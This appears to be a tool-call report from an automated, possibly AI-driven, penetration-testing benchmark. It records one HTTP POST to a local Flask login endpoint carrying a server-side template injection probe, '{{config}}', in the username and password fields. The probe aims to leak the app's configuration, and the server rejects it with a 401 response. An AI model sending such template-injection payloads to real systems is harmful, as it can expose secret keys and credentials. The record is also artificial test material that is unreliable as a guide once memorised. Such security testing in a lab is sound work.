# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-3-1
- **Identifier**: ssti_config_extract
- **Call ID**: 3KXW3JgCQByBbBHs6Z2luA3fnaP

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
body: '{"username":"{{config}}","password":"{{config}}"}'
content-type: application/json
https: auto
method: POST
redirect-times: 3
show-request: "yes"
timeout: 10
url: http://127.0.0.1:5003/login
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:5003/login)
[info] request packet (276 bytes):
POST /login HTTP/1.1
Host: 127.0.0.1:5003
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/json
Content-Length: 49

{"username":"{{config}}","password":"{{config}}"}
[info] remote 127.0.0.1:5003 is open
[info] dns: 88ns, connect: 213.52µs, server: 7.511762ms, total: 18.839188ms
[info] response: HTTP/1.1 401 UNAUTHORIZED (body size: 34)
[info] request packet [size:276] saved to /home/djx/yakit-projects/temp/http-request-703200250.txt
[info] response packet [size:209] saved to /home/djx/yakit-projects/temp/http-response-403513716.txt
[info] response packet (209 bytes):
HTTP/1.1 401 UNAUTHORIZED
Server: Werkzeug/3.0.3 Python/3.8.17
Date: Mon, 07 Dec 2026 07:36:32 GMT
Content-Type: application/json
Connection: close
Content-Length: 34

{"message":"Invalid credentials"}

``````````

## STDERR

(empty)
